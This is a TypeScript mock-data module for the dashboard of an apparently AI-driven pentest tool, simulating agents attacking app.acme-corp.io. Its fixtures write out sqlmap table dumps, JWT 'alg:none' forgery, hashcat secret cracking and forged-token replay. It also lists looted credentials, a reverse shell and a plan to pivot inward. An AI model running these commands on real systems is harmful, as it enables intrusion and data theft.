import type { ApiClient, Unsubscribe } from '../client';
import type {
  Agent,
  AgentGraph,
  AgentUsage,
  CompactionTrigger,
  ContextCompaction,
  Decision,
  EventMsg,
  Finding,
  Run,
  Settings,
} from '../types';
import { mockAgentGraph } from './mockAgents';

const LIVE_RUN = 'run-acme-1';
const ROOT = { id: 'ag-orch', name: 'orchestrator' };
const MIN = 60_000;
const TICK_MS = 7_000;
const PER_TICK = 1_600;
const FRESH = 24_000;
const HELPERS = { tokens: 164_000, cost: 0.21 };
const MODELS = {
  main: { model: 'moonshot/kimi-k3', window: 262_144 },
  small: { model: 'deepseek/deepseek-v4-pro', window: 128_000 },
  local: { model: 'ollama/qwen3-coder', window: null },
};
const SMALL = new Set(['web-exploit', 'auth-tester', 'content-mapper', 'sqli-schema', 'cred-check', 'ssrf-webhooks']);

const FACTS = `Objective: Full web assessment of app.acme-corp.io, in progress.
Scope: *.acme-corp.io. Production, no DoS, 09:00 to 18:00 UTC.

Plan
- t1 Map subdomains and endpoints: done
- t2 Confirm SQL injection on /api/v2/search: in progress
- t3 Test JWT handling on /oauth/token: in progress
- t4 Check object references on /api/v2/users: pending
- t5 Brute force the admin login: dropped, rate limited

Findings
- RC-001 critical, SQL injection, /api/v2/search, verified
- RC-002 critical, auth bypass through JWT algorithm confusion, /oauth/token, verified
- RC-006 high, reading orders of other users, /api/v2/orders/{id}, verified

Credentials and loot
- admin@acme-corp.io, from users_dump.csv
- svc_deploy password hash, from acme_prod.users

Open shells
- revsh 10.0.3.9:4444 on web-01.internal.acme-corp.io`;

const SUMMARY = `**What was tried**

- The search parameter \`q\` is injectable. Error based extraction works, stacked queries do not, because the driver allows one statement per call.
- Default credentials on the admin login failed five times and the host blocked this address. Do not try it again from this server.
- The file upload checks both the extension and the content type. Three bypasses failed.

**In progress**

- web-exploit is reading one row from \`users\` as proof of impact.
- auth-tester has a forged token and is checking which accounts it opens.

**Decisions**

- The operator asked to put the login surface first, so object references wait for a second account.

**Next steps**

1. Check whether the forged token reaches the admin API.
2. Use the shell on web-01 to look at 10.0.3.0/24.`;

const FOCUSED = `${SUMMARY}

**Notes about the admin panel**

- It runs on admin.acme-corp.io behind nginx and shares the session cookie with the main application.
- \`/admin/export\` answers 403 instead of 404 for a normal user, so the route exists.
- The lockout counts per address, not per account.`;

const hash = (text: string) => [...text].reduce((n, c) => (n * 31 + c.charCodeAt(0)) >>> 0, 7);
const iso = (ms: number) => new Date(ms).toISOString();
const costOf = (input: number, output: number) => (input * 0.95 + output * 4) / 1e6;

function executorUsage(agent: Agent): Agent {
  const h = hash(agent.id);
  const spec = agent.name === 'tls-checker' ? MODELS.local : SMALL.has(agent.name) ? MODELS.small : MODELS.main;
  const raw = 14_000 + agent.calls * 2_600 + (h % 9_000);
  const trigger = spec.window ? spec.window * 0.8 : Infinity;
  const inputTokens = agent.calls * 8_400 + (h % 21_000);
  const outputTokens = agent.calls * 420 + (h % 1_900);
  return {
    ...agent,
    model: spec.model,
    contextTokens: Math.round(raw > trigger ? FRESH + ((raw - trigger) % (trigger - FRESH)) : raw),
    contextWindow: spec.window,
    contextEstimated: spec.window === null,
    inputTokens,
    outputTokens,
    costUsd: spec.window === null ? 0 : costOf(inputTokens, outputTokens),
    compactions: raw > trigger ? 1 : 0,
  };
}

interface Step {
  tool: string;
  args: Record<string, unknown>;
  why: string;
  output: string;
}

const command = (cmd: string, why: string, output: string): Step => ({ tool: 'run_command', args: { command: cmd, rationale: why }, why, output });

const STEPS: Record<string, Step[]> = {
  'web-exploit': [
    command('sqlmap --batch -p q -u "https://app.acme-corp.io/api/v2/search?q=1"', 'The search parameter returned a database error, so I am confirming the injection.', "[INFO] testing connection to the target URL\n[INFO] GET parameter 'q' appears to be injectable\n[INFO] the back-end DBMS is MySQL\nback-end DBMS: MySQL >= 8.0\nParameter: q (GET)\n    Type: error-based\n    Title: MySQL >= 5.6 AND error-based - WHERE or HAVING clause (GTID_SUBSET)"),
    command('sqlmap --batch --technique=U --columns -T users -D acme_prod -u "https://app.acme-corp.io/api/v2/search?q=1"', 'I need the column names before I read a single row as proof.', 'Database: acme_prod\nTable: users\n[6 columns]\n+------------+--------------+\n| Column     | Type         |\n+------------+--------------+\n| id         | int          |\n| email      | varchar(190) |\n| pass_hash  | varchar(255) |\n| role       | varchar(32)  |\n| created_at | datetime     |\n| last_login | datetime     |\n+------------+--------------+'),
    command('sqlmap --batch -D acme_prod -T users -C id,email,role --start 1 --stop 1 --dump -u "https://app.acme-corp.io/api/v2/search?q=1"', 'One row is enough to prove the impact. I will not read more.', 'Database: acme_prod\nTable: users\n[1 entry]\n+----+--------------------+-------+\n| id | email              | role  |\n+----+--------------------+-------+\n| 1  | admin@acme-corp.io | admin |\n+----+--------------------+-------+'),
  ],
  'auth-tester': [
    command('jwt_tool "$TOKEN" -X a', 'The header names the algorithm, so I am checking whether the server trusts it.', 'jwttool_1f2 - EXPLOIT: "alg":"none" - this is an exploit targeting the debug feature that allows a token to have no signature\nNew token written to forged.txt'),
    command('hashcat -m 16500 token.txt wordlist.txt --quiet', 'If the secret is short I can sign any token.', 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMDQyIn0.kq3:acme2019'),
    command('curl -s -H "Authorization: Bearer $(cat forged.txt)" https://app.acme-corp.io/api/v2/me', 'Replaying the forged token against an endpoint that shows whose account it is.', '{"id":1,"email":"admin@acme-corp.io","role":"admin"}'),
  ],
  'cache-poison': [
    command('curl -si -H "X-Forwarded-Host: probe.test" https://app.acme-corp.io/ | head -20', 'Looking for a header that changes the page without being part of the cache key.', 'HTTP/2 200\ncache-control: public, max-age=60\nx-cache: MISS\nvary: x-forwarded-host, accept-encoding'),
    command('curl -sI "https://app.acme-corp.io/static/app.js?cb=81"', 'A new query string tells me whether the cache key includes it.', 'HTTP/2 200\nx-cache: MISS\nage: 0\ncontent-type: application/javascript'),
  ],
  orchestrator: [
    { tool: 'delegate', args: { executor: 'auth-tester', objective: 'Test JWT handling on /oauth/token for algorithm confusion and weak secrets', objective_id: 't3' }, why: 'The operator wants the login surface first, and the token endpoint is the shortest way in.', output: 'auth-tester started' },
    { tool: 'update_plan', args: { tasks: [{ id: 't2', status: 'in_progress' }, { id: 't3', status: 'in_progress' }] }, why: 'Two tasks are now running at the same time.', output: 'plan saved, 5 tasks' },
    { tool: 'record_finding', args: { title: 'Auth bypass via JWT alg confusion', severity: 'critical', location: '/oauth/token' }, why: 'The forged token opened an admin account, so this is confirmed.', output: '{"id": "RC-002", "status": "verified"}' },
    { tool: 'await_executors', args: { executors: ['web-exploit', 'auth-tester', 'cache-poison'] }, why: 'Nothing else can start until one of the three reports back.', output: '1 of 3 finished' },
  ],
};

function genericSteps(agent: Agent): Step[] {
  const seed = hash(agent.name) % 3;
  const first = [
    command('curl -sik https://app.acme-corp.io/ | head -40', 'Reading the response first, to see what is in front of the application.', 'HTTP/2 200\nserver: nginx/1.24.0\nx-powered-by: Express\nset-cookie: sid=s%3A8f1; Path=/; HttpOnly'),
    { tool: 'nmap_scan', args: { target: 'app.acme-corp.io', ports: '1-1000' }, why: 'I need the open services before choosing a tool.', output: '22/tcp  open  ssh    OpenSSH 9.6\n80/tcp  open  http   nginx 1.24.0\n443/tcp open  https  nginx 1.24.0' },
    { tool: 'web_discover', args: { url: 'https://app.acme-corp.io', wordlist: 'common' }, why: 'Listing the routes gives me the places worth testing.', output: '/api/v2/search  200\n/api/v2/users   401\n/static/        200\n/admin/export   403' },
  ][seed]!;
  const line = agent.action && agent.action !== 'report' ? agent.action : 'curl -s https://app.acme-corp.io/api/v2/health';
  return [first, command(line, 'This is the most direct check for the objective.', 'HTTP/2 200\ncontent-type: application/json\n\n{"status":"ok"}')];
}

export function mockDecisions(agent: Agent, now: number): Decision[] {
  const start = Date.parse(agent.startedAt ?? '') || now;
  const end = agent.finishedAt ? Date.parse(agent.finishedAt) : null;
  const pool = STEPS[agent.name] ?? genericSteps(agent);
  const live = end === null;
  const every = live ? TICK_MS : Math.max(4_000, ((end ?? now) - start) / 7);
  const until = live ? (agent.status === 'waiting' ? start + 6 * TICK_MS : now) : end - 1;
  const total = Math.max(1, Math.floor((until - start) / every) + 1);
  const from = Math.max(0, total - 60);
  const rows: Decision[] = [];
  for (let i = from; i < total; i += 1) {
    const step = pool[i % pool.length]!;
    const pending = live && agent.status === 'running' && i === total - 1;
    rows.push({
      id: `dec-${agent.id}-${i}`, runId: agent.runId, sessionId: 'ses-acme', agent: agent.name, agentId: agent.id,
      intent: agent.objective ?? '', tool: step.tool, args: JSON.stringify(step.args), rationale: step.why,
      resultSummary: pending ? '' : step.output, outcome: pending ? 'pending' : 'ok', tokens: 0,
      ts: iso(start + i * every),
    });
  }
  if (end !== null) {
    rows.push({
      id: `dec-${agent.id}-report`, runId: agent.runId, sessionId: 'ses-acme', agent: agent.name, agentId: agent.id,
      intent: agent.objective ?? '', tool: 'report', args: JSON.stringify({ summary: agent.outcome }), rationale: '',
      resultSummary: agent.outcome ?? '', outcome: agent.status === 'failed' ? 'error' : 'ok', tokens: 0, ts: iso(end),
    });
  }
  return rows;
}

export interface ContextMock {
  graph(runId: string): AgentGraph;
  events(runId: string): EventMsg[];
  decorate(run: Run): Run;
  statusChanged(): void;
  onEvent(runId: string, cb: (e: EventMsg) => void): Unsubscribe;
  client: Pick<ApiClient['runs'], 'decisions' | 'context' | 'compactions' | 'compact'>;
  subscribe: ApiClient['agents']['subscribe'];
}

const FOUND_BY: Record<string, string> = {
  'RC-001': 'ag-web', 'RC-002': 'ag-auth', 'RC-011': 'ag-3-6', 'RC-014': 'ag-3-2',
};

export function createContextMock({
  base,
  runs,
  findings,
  settings,
  delay,
}: {
  base: number;
  runs: () => Run[];
  findings: Finding[];
  settings: () => Settings;
  delay: (ms?: number) => Promise<void>;
}): ContextMock {
  const listeners = new Map<string, Set<(e: EventMsg) => void>>();
  const pending = new Set<string>();
  const past = new Map<string, ContextCompaction[]>();
  const requests = new Map<string, EventMsg[]>();
  let seq = 0;
  let skipped = 0;
  const pauses: { at: number; length: number }[] = [];
  let stoppedAt: number | null = null;

  const clock = (): number => {
    const now = Date.now();
    const status = runs().find((r) => r.id === LIVE_RUN)?.status;
    if (status === 'running') {
      if (stoppedAt !== null) {
        pauses.push({ at: stoppedAt - skipped, length: now - stoppedAt });
        skipped += now - stoppedAt;
      }
      stoppedAt = null;
    } else {
      stoppedAt ??= now;
    }
    return (stoppedAt ?? now) - skipped;
  };
  const wall = (ts: string): string => {
    const at = Date.parse(ts);
    return iso(pauses.reduce((sum, p) => (p.at < at ? sum + p.length : sum), at));
  };
  let compactedAt = base - 9 * MIN;

  findings.forEach((f) => {
    const agentId = FOUND_BY[f.id];
    if (agentId && !f.decisionId) f.decisionId = `dec-${agentId}-0`;
  });

  const row = (
    runId: string, agent: { id: string; name: string }, at: number, before: number, after: number,
    trigger: CompactionTrigger, extra: Partial<ContextCompaction> = {},
  ): ContextCompaction => ({
    id: `cmp-${++seq}`, runId, agentId: agent.id, agent: agent.name, trigger, method: 'summary', focus: null,
    model: MODELS.main.model, tokensBefore: before, tokensAfter: after, window: MODELS.main.window,
    messagesDropped: Math.round(before / 2_900), summary: SUMMARY, facts: FACTS, note: null, costUsd: 0.031, ts: iso(at), ...extra,
  });

  past.set(LIVE_RUN, [
    row(LIVE_RUN, ROOT, base - 37 * MIN, 210_300, 26_100, 'auto'),
    row(LIVE_RUN, ROOT, base - 9 * MIN, 182_400, FRESH, 'manual', { focus: 'keep the notes about the admin panel', summary: FOCUSED }),
  ]);

  const limits = () => settings().execution;
  const threshold = (window: number) => Math.round((window * (limits().compactAtPercent ?? 80)) / 100);
  const eventOf = (c: ContextCompaction): EventMsg => ({
    id: `ev-${c.id}`, ts: c.ts, runId: c.runId, source: c.agent, agentId: c.agentId, type: 'compaction',
    text: JSON.stringify({
      id: c.id, agentId: c.agentId, agent: c.agent, before: c.tokensBefore, after: c.tokensAfter,
      window: c.window, trigger: c.trigger, method: c.method,
    }),
  });
  const add = (c: ContextCompaction) => {
    past.set(c.runId, [...(past.get(c.runId) ?? []), c]);
    if (c.agentId === ROOT.id) compactedAt = clock();
    listeners.get(c.runId)?.forEach((cb) => cb(eventOf(c)));
  };

  const liveTokens = (now: number): number => {
    const mine = (past.get(LIVE_RUN) ?? []).filter((c) => c.agentId === ROOT.id);
    const last = mine[mine.length - 1]!;
    const tokens = last.tokensAfter + Math.max(0, Math.floor((now - compactedAt) / TICK_MS)) * PER_TICK;
    if (limits().autoCompact === false || tokens < threshold(MODELS.main.window)) {
      return Math.min(tokens, MODELS.main.window - 6_000);
    }
    add(row(LIVE_RUN, ROOT, Date.now(), tokens, FRESH, 'auto'));
    return FRESH;
  };

  const rootOf = (run: Run, now = clock()): Agent | null => {
    if (run.id === LIVE_RUN) return graph(run.id, now).nodes[0] ?? null;
    if (!run.tokens) return null;
    const planning = run.kind === 'planning';
    const last = (past.get(run.id) ?? []).at(-1);
    return {
      id: `ag-root-${run.id}`, runId: run.id, name: planning ? 'planner' : 'orchestrator', role: 'root', status: 'idle',
      action: '', calls: 0, model: run.model, contextTokens: last?.tokensAfter ?? Math.min(run.tokens, 48_200),
      contextWindow: planning ? MODELS.main.window : null, contextEstimated: false,
      inputTokens: Math.round(run.tokens * 0.94), outputTokens: Math.round(run.tokens * 0.06), costUsd: run.costUsd,
      compactions: past.get(run.id)?.length ?? 0,
    };
  };

  const graph = (runId: string, now = clock()): AgentGraph => {
    const g = mockAgentGraph(runId, base, now);
    if (!g.nodes.length) return g;
    const tokens = liveTokens(now);
    const nodes = g.nodes.map((n) => {
      if (n.id !== ROOT.id) return executorUsage(n);
      const inputTokens = 610_000 + n.calls * 9_800;
      const outputTokens = 21_000 + n.calls * 460;
      return {
        ...n, model: MODELS.main.model, contextTokens: tokens, contextWindow: MODELS.main.window, contextEstimated: false,
        inputTokens, outputTokens, costUsd: costOf(inputTokens, outputTokens), compactions: past.get(runId)?.length ?? 0,
      };
    });
    return { ...g, nodes };
  };

  const onWall = (agent: Agent): Agent => ({
    ...agent,
    startedAt: agent.startedAt ? wall(agent.startedAt) : agent.startedAt,
    finishedAt: agent.finishedAt ? wall(agent.finishedAt) : agent.finishedAt,
  });

  const agentEvents = (agent: Agent): EventMsg[] => {
    const ev = (key: string, at: string, type: EventMsg['type'], text: string): EventMsg => ({
      id: `ev-${agent.id}-${key}`, ts: at, runId: agent.runId, source: agent.name, agentId: agent.id, type, text,
    });
    if (agent.id === ROOT.id) return [];
    const out = agent.startedAt ? [ev('start', agent.startedAt, 'steer', `delegated: ${agent.objective ?? ''}`)] : [];
    if (agent.finishedAt) out.push(ev('end', agent.finishedAt, 'steer', `executor done: ${agent.outcome ?? ''}`));
    return out;
  };

  const find = (id: string): Run => {
    const run = runs().find((r) => r.id === id);
    if (!run) throw Object.assign(new Error('404 run not found'), { status: 404 });
    return run;
  };

  const compactNow = (runId: string, focus?: string) => {
    pending.delete(runId);
    const agent = rootOf(find(runId));
    if (!agent?.contextTokens) return;
    const after = Math.min(FRESH, Math.round(agent.contextTokens * 0.45));
    add(row(runId, agent, Date.now(), agent.contextTokens, after, 'manual', {
      window: agent.contextWindow, focus: focus ?? null, summary: focus ? FOCUSED : SUMMARY,
    }));
  };

  return {
    graph(runId) {
      const g = graph(runId);
      return { ...g, nodes: g.nodes.map(onWall) };
    },
    events: (runId) => [
      ...graph(runId).nodes.map(onWall).flatMap(agentEvents),
      ...(past.get(runId) ?? []).map(eventOf),
      ...(requests.get(runId) ?? []),
    ].sort((a, b) => Date.parse(b.ts) - Date.parse(a.ts)),
    decorate(run) {
      if (run.id !== LIVE_RUN) return run;
      const sum = (pick: (a: Agent) => number) => graph(run.id).nodes.reduce((n, a) => n + pick(a), 0);
      const inputTokens = sum((a) => a.inputTokens ?? 0) + HELPERS.tokens;
      const outputTokens = sum((a) => a.outputTokens ?? 0);
      return { ...run, inputTokens, outputTokens, tokens: inputTokens + outputTokens, costUsd: sum((a) => a.costUsd ?? 0) + HELPERS.cost };
    },
    statusChanged: () => void clock(),
    onEvent(runId, cb) {
      const set = listeners.get(runId) ?? new Set();
      set.add(cb);
      listeners.set(runId, set);
      return () => void set.delete(cb);
    },
    client: {
      async decisions(runId, params) {
        await delay();
        const now = clock();
        const rows = graph(runId, now).nodes
          .filter((a) => !params?.agentId || a.id === params.agentId)
          .flatMap((a) => mockDecisions(a, now))
          .map((d) => ({ ...d, ts: wall(d.ts) }))
          .sort((a, b) => Date.parse(a.ts) - Date.parse(b.ts));
        if (params?.newest) rows.reverse();
        return rows.slice(params?.offset ?? 0, (params?.offset ?? 0) + (params?.limit ?? rows.length));
      },
      async context(runId) {
        await delay();
        const agent = rootOf(find(runId));
        return {
          runId, agent, autoCompact: limits().autoCompact ?? true,
          compactAtTokens: agent?.contextWindow ? threshold(agent.contextWindow) : null, pending: pending.has(runId),
        };
      },
      async compactions(runId) {
        await delay();
        return structuredClone(past.get(runId) ?? []);
      },
      async compact(runId, focus) {
        await delay();
        const run = find(runId);
        if (!rootOf(run)?.contextTokens) {
          throw Object.assign(new Error('409 Conflict'), { status: 409, detail: 'There is nothing to compact yet.' });
        }
        pending.add(runId);
        const asked: EventMsg = {
          id: `ev-ask-${++seq}`, ts: iso(Date.now()), runId, source: 'operator', type: 'compaction',
          text: JSON.stringify({ state: 'requested', agent: rootOf(run)!.name, focus: focus ?? '' }),
        };
        requests.set(runId, [...(requests.get(runId) ?? []), asked]);
        listeners.get(runId)?.forEach((cb) => cb(asked));
        setTimeout(() => compactNow(runId, focus), 2_600);
        return { status: run.status === 'running' || run.status === 'paused' ? 'next_step' : 'started' };
      },
    },
    subscribe(runId, cb) {
      const timer = setInterval(() => {
        graph(runId).nodes
          .filter((a) => a.status === 'running')
          .forEach((a) => cb({
            id: a.id, runId, name: a.name, model: a.model, contextTokens: a.contextTokens, contextWindow: a.contextWindow,
            contextEstimated: a.contextEstimated, inputTokens: a.inputTokens, outputTokens: a.outputTokens,
            costUsd: a.costUsd, compactions: a.compactions,
          } satisfies AgentUsage));
      }, 3_500);
      return () => clearInterval(timer);
    },
  };
}
